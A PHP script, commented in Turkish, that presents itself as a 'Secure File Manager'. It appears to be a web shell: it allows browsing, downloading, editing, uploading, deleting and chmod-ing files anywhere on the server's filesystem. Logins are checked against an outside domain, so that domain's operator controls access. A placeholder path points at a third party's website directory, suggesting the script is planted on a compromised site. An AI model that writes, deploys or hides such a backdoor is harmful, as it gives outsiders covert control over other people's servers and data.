<?php
/**
 * manager.php — PHP 7.x+
 * Oturum açma + dosya yöneticisi: listele, indir, düzenle, yeniden adlandır, sil, chmod,
 * yükle, klasör/dosya oluştur. BASE sınırı YOK (tüm dosya sistemi gezilebilir).
 * Giriş: https://api.scanyalxbonuslar.com/login.php (yanıt "success" içerirse giriş yapılır)
 *
 * Not: Bilerek komut/SSH ÇALIŞTIRMA yok.
 */

declare(strict_types=1);
session_start();

/* ===================== AYARLAR ===================== */
$TITLE = 'Secure File Manager';
$LOGIN_ENDPOINT = 'https://api.scanyalxbonuslar.com/login.php';
$START_PATH = __DIR__; // açılış konumu
$ALLOW_EDIT_MAX_BYTES = 2 * 1024 * 1024; // editörde açma sınırı
/* ================================================== */

function h(string $s): string { return htmlspecialchars($s, ENT_QUOTES, 'UTF-8'); }
function fmt_bytes(int $b): string {
    if ($b < 1024) return $b.' B';
    $u = ['KB','MB','GB','TB'];
    $i = (int)floor(log($b, 1024));
    return round($b / pow(1024, $i), 2).' '.$u[$i-1];
}
function perms_o(string $p): string { return substr(sprintf('%o', @fileperms($p)), -4) ?: '----'; }
function csrf(): string { if (empty($_SESSION['csrf'])) $_SESSION['csrf'] = bin2hex(random_bytes(32)); return $_SESSION['csrf']; }
function check_csrf(): void {
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $t = $_POST['csrf'] ?? '';
        if (!$t || !hash_equals($_SESSION['csrf'] ?? '', $t)) { http_response_code(400); exit('Bad CSRF'); }
    }
}

/** Yol normalizasyonu: 
 *  - $path absolute ise temizleyip döner
 *  - relative ise $cwd üzerine ekler
 *  - var olmayan hedeflerde de düzgün string döndürür (mkdir/mkfile için)
 */
function normalize_path(string $cwd, string $path): string {
    $path = trim($path);
    if ($path === '') return $cwd === '' ? '/' : $cwd;
    if ($path[0] === DIRECTORY_SEPARATOR) {
        $candidate = $path;
    } else {
        $candidate = rtrim($cwd, DIRECTORY_SEPARATOR).DIRECTORY_SEPARATOR.$path;
    }
    // çoklu slash temizliği
    $candidate = preg_replace('#/+#', '/', $candidate);
    // .. ve . bileşenleri çöz (var olmayan yol için manuel çözüm)
    $parts = [];
    foreach (explode('/', $candidate) as $seg) {
        if ($seg === '' || $seg === '.') continue;
        if ($seg === '..') { array_pop($parts); continue; }
        $parts[] = $seg;
    }
    $normalized = '/'.implode('/', $parts);
    return $normalized === '' ? '/' : $normalized;
}

/** Breadcrumb: absolute path'ı parçalayıp tıklanabilir yapı döndürür */
function breadcrumb_abs(string $cwd): array {
    $cwd = $cwd === '' ? '/' : $cwd;
    if ($cwd !== '/' && substr($cwd, -1) === '/') $cwd = rtrim($cwd, '/');
    $items = [['/', '/']]; // root
    if ($cwd === '/' ) return $items;
    $acc = '';
    foreach (explode('/', ltrim($cwd, '/')) as $seg) {
        if ($seg === '') continue;
        $acc .= '/'.$seg;
        $items[] = [$seg, $acc];
    }
    return $items;
}

/* ===================== AUTH ===================== */
function is_authed(): bool { return !empty($_SESSION['authed']); }
function do_login(string $user, string $pass, string $endpoint): bool {
    $ch = curl_init($endpoint);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 15,
        CURLOPT_POSTFIELDS => http_build_query(['username'=>$user,'password'=>$pass]),
        CURLOPT_USERAGENT => 'SecureFileManager/1.2',
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_SSL_VERIFYHOST => 2,
    ]);
    $res  = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    if ($res === false || $code >= 400) return false;
    return stripos($res, 'success') !== false;
}

if (isset($_POST['action']) && $_POST['action'] === 'login') {
    check_csrf();
    $u = trim($_POST['username'] ?? '');
    $p = trim($_POST['password'] ?? '');
    if ($u !== '' && $p !== '' && do_login($u, $p, $LOGIN_ENDPOINT)) {
        $_SESSION['authed'] = true; $_SESSION['user'] = $u;
        header('Location: '.$_SERVER['PHP_SELF']); exit;
    } else {
        $login_error = 'Giriş başarısız.';
    }
}
if (isset($_GET['logout'])) { session_destroy(); header('Location: '.$_SERVER['PHP_SELF']); exit; }

/* ===================== LOGIN UI ===================== */
if (!is_authed()): ?>
<!doctype html><html lang="tr"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title><?=h($TITLE)?> – Giriş</title>
<style>
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,Ubuntu,Arial,sans-serif;background:#0f172a;color:#e2e8f0;display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.card{background:#111827;border:1px solid #1f2937;border-radius:16px;padding:28px;box-shadow:0 10px 30px rgba(0,0,0,.35);width:min(420px,94vw)}
h1{margin:0 0 16px;font-size:20px}
input{width:100%;padding:10px 12px;margin:8px 0;background:#0b1220;border:1px solid #253045;color:#e2e8f0;border-radius:10px}
button{width:100%;padding:10px 14px;margin-top:12px;background:#2563eb;border:none;color:#fff;border-radius:10px;cursor:pointer}
.err{color:#f87171;margin-top:8px}
</style></head><body>
<form class="card" method="post">
  <h1><?=h($TITLE)?> – Giriş</h1>
  <input type="hidden" name="action" value="login">
  <input type="hidden" name="csrf" value="<?=h(csrf())?>">
  <label>Kullanıcı Adı</label><input name="username" required>
  <label>Şifre</label><input name="password" type="password" required>
  <button type="submit">Giriş Yap</button>
  <?php if (!empty($login_error)): ?><div class="err"><?=h($login_error)?></div><?php endif; ?>
</form>
</body></html>
<?php exit; endif;

/* ===================== ROUTING/ACTIONS ===================== */
$cwd = $_GET['path'] ?? $START_PATH;
$cwd = normalize_path('/', $cwd); // absolute yap

$act = $_POST['act'] ?? $_GET['act'] ?? '';
if ($_SERVER['REQUEST_METHOD'] === 'POST') check_csrf();

$msg = '';

function rrmdir(string $dir): bool {
    if (is_link($dir) || is_file($dir)) return @unlink($dir);
    $items = @scandir($dir);
    if ($items === false) return false;
    foreach ($items as $i) {
        if ($i === '.' || $i === '..') continue;
        $p = $dir . DIRECTORY_SEPARATOR . $i;
        if (is_dir($p) && !is_link($p)) rrmdir($p); else @unlink($p);
    }
    return @rmdir($dir);
}

try {
    switch ($act) {
        case 'mkdir':
            $name = trim($_POST['name'] ?? '');
            if ($name === '') throw new RuntimeException('İsim boş');
            $target = normalize_path($cwd, $name);
            if (!@mkdir($target, 0755, true)) throw new RuntimeException('mkdir başarısız');
            $msg = 'Klasör oluşturuldu.'; break;

        case 'mkfile':
            $name = trim($_POST['name'] ?? '');
            if ($name === '') throw new RuntimeException('İsim boş');
            $target = normalize_path($cwd, $name);
            if (file_exists($target)) throw new RuntimeException('Dosya zaten var');
            if (@file_put_contents($target, '') === false) throw new RuntimeException('Oluşturma başarısız');
            $msg = 'Dosya oluşturuldu.'; break;

        case 'rename':
            $from = normalize_path('/', $_POST['from'] ?? '');
            $to   = normalize_path(dirname($from), $_POST['to'] ?? '');
            if (!@rename($from, $to)) throw new RuntimeException('Yeniden adlandırma başarısız');
            $msg = 'Yeniden adlandırıldı.'; $cwd = dirname($to); break;

        case 'delete':
            $target = normalize_path('/', $_POST['target'] ?? '');
            $ok = is_dir($target) ? rrmdir($target) : @unlink($target);
            if (!$ok) throw new RuntimeException('Silme başarısız');
            $msg = 'Silindi.'; $cwd = dirname($target); break;

        case 'chmod':
            $target = normalize_path('/', $_POST['target'] ?? '');
            $perm   = $_POST['perm'] ?? '0644';
            if (!@chmod($target, octdec($perm))) throw new RuntimeException('chmod başarısız');
            $msg = 'İzin değişti.'; break;

        case 'upload':
            if (!isset($_FILES['file'])) throw new RuntimeException('Dosya yok');
            if ($_FILES['file']['error'] !== UPLOAD_ERR_OK) throw new RuntimeException('Yükleme hatası');
            $dest = normalize_path($cwd, basename($_FILES['file']['name']));
            if (!@move_uploaded_file($_FILES['file']['tmp_name'], $dest)) throw new RuntimeException('Taşıma başarısız');
            $msg = 'Yüklendi.'; break;

        case 'save':
            $file = normalize_path('/', $_POST['file'] ?? '');
            $content = $_POST['content'] ?? '';
            if (strlen($content) > $ALLOW_EDIT_MAX_BYTES) throw new RuntimeException('Dosya çok büyük');
            if (@file_put_contents($file, $content) === false) throw new RuntimeException('Kaydetme başarısız');
            $msg = 'Kaydedildi.'; $cwd = dirname($file); break;

        case 'goto':
            $goto = normalize_path($cwd, $_POST['goto'] ?? '');
            $cwd = $goto; $msg = 'Konuma gidildi.'; break;

        case 'quick_delete':
            $qd = normalize_path($cwd, $_POST['quick_target'] ?? '');
            $ok = is_dir($qd) ? rrmdir($qd) : @unlink($qd);
            if (!$ok) throw new RuntimeException('Hızlı silme başarısız');
            $msg = 'Hızlı silme tamam.'; $cwd = dirname($qd); break;

        default: /* no-op */
    }
} catch (Throwable $e) { $msg = 'Hata: '.$e->getMessage(); }

/* ========== Download (GET) ========== */
if (($act === 'download') && isset($_GET['file'])) {
    $file = normalize_path('/', $_GET['file']);
    if (!is_file($file) || !is_readable($file)) { http_response_code(404); exit('Yok'); }
    header('Content-Type: application/octet-stream');
    header('Content-Length: '.filesize($file));
    header('Content-Disposition: attachment; filename="'.basename($file).'"');
    readfile($file); exit;
}

/* ========== LİSTE ========== */
$parent = $cwd === '/' ? '/' : dirname($cwd);
$entries = @scandir($cwd);
if ($entries === false) { $entries = []; $msg = $msg ?: 'Bu dizin okunamıyor.'; }

$dirs = $files = [];
foreach ($entries as $e) {
    if ($e === '.' || $e === '..') continue;
    $full = $cwd . DIRECTORY_SEPARATOR . $e;
    if (is_dir($full)) $dirs[] = $e; else $files[] = $e;
}
natcasesort($dirs); $dirs = array_values($dirs);
natcasesort($files); $files = array_values($files);

/* ========== Edit Modal ========== */
$editFile = null; $editContent = '';
$actGet = $_GET['act'] ?? '';
if ($actGet === 'edit' && isset($_GET['file'])) {
    $editFile = normalize_path('/', $_GET['file']);
    if (is_file($editFile) && is_readable($editFile)) {
        $size = (int)@filesize($editFile);
        $editContent = ($size <= $ALLOW_EDIT_MAX_BYTES) ? (file_get_contents($editFile) ?: '') : "// [Dosya büyük: ".fmt_bytes($size)."]";
    } else $editFile = null;
}

/* ========== Breadcrumb ========== */
$crumbs = breadcrumb_abs($cwd);
?>
<!doctype html>
<html lang="tr">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title><?=h($TITLE)?></title>
<style>
:root{--bg:#0b1220;--card:#0f172a;--muted:#94a3b8;--border:#1f2937;--txt:#e2e8f0;--pri:#2563eb;--danger:#ef4444;--ok:#22c55e}
*{box-sizing:border-box} body{margin:0;background:var(--bg);color:var(--txt);font-family:system-ui,-apple-system,Segoe UI,Roboto,Ubuntu,Arial,sans-serif}
.top{display:flex;gap:12px;align-items:center;justify-content:space-between;padding:14px 18px;border-bottom:1px solid var(--border);background:var(--card)}
.top .path{font-size:12px;color:var(--muted)}
.path a{color:#93c5fd;text-decoration:none}
.path a:hover{text-decoration:underline}
.btn{padding:8px 12px;border-radius:10px;border:1px solid var(--border);background:#182235;color:#fff;cursor:pointer}
.btn.pri{background:var(--pri);border-color:var(--pri)}
.btn.dan{background:var(--danger);border-color:var(--danger)}
.wrap{max-width:1200px;margin:18px auto;padding:0 12px}
.panel{background:var(--card);border:1px solid var(--border);border-radius:16px;padding:12px;margin:0 0 12px}
.grid{background:var(--card);border:1px solid var(--border);border-radius:16px;overflow:hidden}
table{width:100%;border-collapse:collapse}
th,td{padding:10px;border-bottom:1px solid var(--border);font-size:14px}
th{background:#0e1629;text-align:left;color:#cbd5e1}
tr:hover{background:#0e1a31}
.note{margin:10px 0;color:#a1a1aa}
.forms{display:flex;gap:8px;flex-wrap:wrap;margin:12px 0}
input[type=text]{padding:8px 10px;border:1px solid var(--border);border-radius:10px;background:#0b1220;color:#fff}
input[type=file]{color:#cbd5e1}
.modal{position:fixed;inset:0;background:rgba(2,6,23,.7);display:flex;align-items:center;justify-content:center}
.card{background:var(--card);border:1px solid var(--border);border-radius:16px;padding:16px;max-width:min(900px,96vw);width:100%}
textarea{width:100%;min-height:60vh;resize:vertical;padding:12px;border-radius:12px;border:1px solid var(--border);background:#0b1220;color:#e2e8f0;font-family:ui-monospace,Consolas,monaco,monospace;font-size:13px;line-height:1.5}
.perms{font-family:ui-monospace,monospace}
a.link{color:#93c5fd;text-decoration:none}
a.link:hover{text-decoration:underline}
</style>
<script>
function go(p){ const url=new URL(location.href); url.searchParams.set('path',p); url.searchParams.delete('act'); url.searchParams.delete('file'); location.href=url.toString(); }
function dl(f){ const url=new URL(location.href); url.searchParams.set('act','download'); url.searchParams.set('file',f); location.href=url.toString(); }
function ed(f){ const url=new URL(location.href); url.searchParams.set('act','edit'); url.searchParams.set('file',f); location.href=url.toString(); }
</script>
</head>
<body>
<div class="top">
  <div>
    <div><?=h($TITLE)?></div>
    <div class="path">
      <?php foreach ($crumbs as $i=>$c): [$label,$p] = $c; ?>
        <?php if ($i>0): ?> / <?php endif; ?>
        <a href="javascript:go('<?=h($p)?>')"><?=h($label)?></a>
      <?php endforeach; ?>
    </div>
  </div>
  <div><a class="btn" href="?logout=1">Çıkış (<?=h($_SESSION['user']??'')?>)</a></div>
</div>

<div class="wrap">
  <?php if ($msg): ?><div class="note"><?=h($msg)?></div><?php endif; ?>

  <!-- İşlemler -->
  <div class="panel">
    <strong>İşlemler</strong>
    <div class="forms" style="align-items:center">
      <form method="post" class="forms">
        <input type="hidden" name="csrf" value="<?=h(csrf())?>">
        <input type="hidden" name="act" value="goto">
        <input type="text" name="goto" placeholder="Yola git: /var/www/vhosts/fueradelugar.viajes.carrefour.es/httpdocs" style="min-width:420px">
        <button class="btn">Git</button>
      </form>

      <form method="post" class="forms" onsubmit="return confirm('Hedef kalıcı olarak silinsin mi?')">
        <input type="hidden" name="csrf" value="<?=h(csrf())?>">
        <input type="hidden" name="act" value="quick_delete">
        <input type="text" name="quick_target" placeholder="Hızlı sil: /.../httpdocs/x" style="min-width:420px">
        <button class="btn dan">Hızlı Sil</button>
      </form>
    </div>
  </div>

  <!-- Klasör/Dosya Eylemleri -->
  <div class="forms">
    <?php if ($cwd !== '/'): ?><button class="btn" onclick="go('<?=h($parent)?>')">⬅ Üst Klasör</button><?php endif; ?>
    <form method="post" class="forms">
      <input type="hidden" name="csrf" value="<?=h(csrf())?>">
      <input type="hidden" name="act" value="mkdir">
      <input type="text" name="name" placeholder="Yeni klasör adı" required>
      <button class="btn">Klasör Oluştur</button>
    </form>
    <form method="post" class="forms">
      <input type="hidden" name="csrf" value="<?=h(csrf())?>">
      <input type="hidden" name="act" value="mkfile">
      <input type="text" name="name" placeholder="Yeni dosya adı" required>
      <button class="btn">Dosya Oluştur</button>
    </form>
    <form method="post" enctype="multipart/form-data" class="forms">
      <input type="hidden" name="csrf" value="<?=h(csrf())?>">
      <input type="hidden" name="act" value="upload">
      <input type="file" name="file" required>
      <button class="btn pri">Yükle</button>
    </form>
  </div>

  <div class="grid">
    <table>
      <thead><tr><th>Ad</th><th>Tür</th><th>Boyut</th><th>İzin</th><th>İşlemler</th></tr></thead>
      <tbody>
      <?php foreach ($dirs as $e):
            $full = ($cwd === '/' ? '' : $cwd).DIRECTORY_SEPARATOR.$e;
            $full = preg_replace('#/+#','/',$full); ?>
        <tr>
          <td><a class="link" href="javascript:go('<?=h($full)?>')">📁 <?=h($e)?></a></td>
          <td>Klasör</td><td>-</td><td class="perms"><?=h(perms_o($full))?></td>
          <td>
            <form method="post" style="display:inline" onsubmit="return confirm('Silinsin mi?')">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="delete">
              <input type="hidden" name="target" value="<?=h($full)?>"><button class="btn dan">Sil</button>
            </form>
            <form method="post" style="display:inline">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="rename">
              <input type="hidden" name="from" value="<?=h($full)?>"><input type="text" name="to" placeholder="Yeni ad" style="width:160px">
              <button class="btn">Yeniden Adlandır</button>
            </form>
            <form method="post" style="display:inline">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="chmod">
              <input type="hidden" name="target" value="<?=h($full)?>"><input type="text" name="perm" value="<?=h(perms_o($full))?>" style="width:80px">
              <button class="btn">chmod</button>
            </form>
          </td>
        </tr>
      <?php endforeach; ?>

      <?php foreach ($files as $e):
            $full = ($cwd === '/' ? '' : $cwd).DIRECTORY_SEPARATOR.$e;
            $full = preg_replace('#/+#','/',$full);
            $size = (int)@filesize($full); ?>
        <tr>
          <td><?=h($e)?></td>
          <td>Dosya</td><td><?=fmt_bytes($size)?></td><td class="perms"><?=h(perms_o($full))?></td>
          <td>
            <button class="btn" onclick="dl('<?=h($full)?>')">İndir</button>
            <button class="btn" onclick="ed('<?=h($full)?>')">Düzenle</button>
            <form method="post" style="display:inline" onsubmit="return confirm('Silinsin mi?')">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="delete">
              <input type="hidden" name="target" value="<?=h($full)?>"><button class="btn dan">Sil</button>
            </form>
            <form method="post" style="display:inline">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="rename">
              <input type="hidden" name="from" value="<?=h($full)?>"><input type="text" name="to" placeholder="Yeni ad" style="width:160px">
              <button class="btn">Yeniden Adlandır</button>
            </form>
            <form method="post" style="display:inline">
              <input type="hidden" name="csrf" value="<?=h(csrf())?>"><input type="hidden" name="act" value="chmod">
              <input type="hidden" name="target" value="<?=h($full)?>">
              <input type="text" name="perm" value="<?=h(perms_o($full))?>" style="width:80px">
              <button class="btn">chmod</button>
            </form>
          </td>
        </tr>
      <?php endforeach; ?>
      </tbody>
    </table>
  </div>
</div>

<?php if ($editFile): ?>
<div class="modal" onclick="if(event.target===this) location.href='<?=h($_SERVER['PHP_SELF']).'?path='.urlencode($cwd)?>'">
  <div class="card">
    <h3 style="margin:0 0 10px">Düzenle: <?=h($editFile)?></h3>
    <form method="post">
      <input type="hidden" name="csrf" value="<?=h(csrf())?>">
      <input type="hidden" name="act" value="save">
      <input type="hidden" name="file" value="<?=h($editFile)?>">
      <textarea name="content"><?=h($editContent)?></textarea>
      <div style="display:flex;gap:8px;justify-content:flex-end;margin-top:10px">
        <a class="btn" href="<?=h($_SERVER['PHP_SELF']).'?path='.urlencode($cwd)?>">Kapat</a>
        <button class="btn pri" type="submit">Kaydet</button>
      </div>
    </form>
    <div class="note">Boyut: <?=h(fmt_bytes((int)@filesize($editFile)))?> — editörde sınır: <?= number_format($ALLOW_EDIT_MAX_BYTES) ?> bayt.</div>
  </div>
</div>
<?php endif; ?>
</body></html>
